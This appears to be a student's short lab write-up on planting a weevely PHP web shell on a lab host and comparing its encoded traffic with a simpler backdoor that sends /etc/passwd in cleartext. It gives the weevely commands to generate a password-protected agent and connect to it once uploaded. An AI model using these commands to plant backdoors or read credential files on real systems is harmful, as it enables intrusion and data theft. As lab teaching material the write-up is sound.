This lab covered using weevely to install a backdoor and compare the differences in data handling between weevely and a simpler backdoor.  

When using the simple backdoor, the contents of `/etc/passwd` were included in the TCP stream in cleartext, whereas when using weevely and `cat`ing `/etc/passwd`, the contents of the file were presented encoded

### Weevely commands

`weevely-fixed generate {password} {path_to_agent.php}` \
`weevely-fixed http://10.0.5.25/{path_to_uploaded_agent.php} {password}`
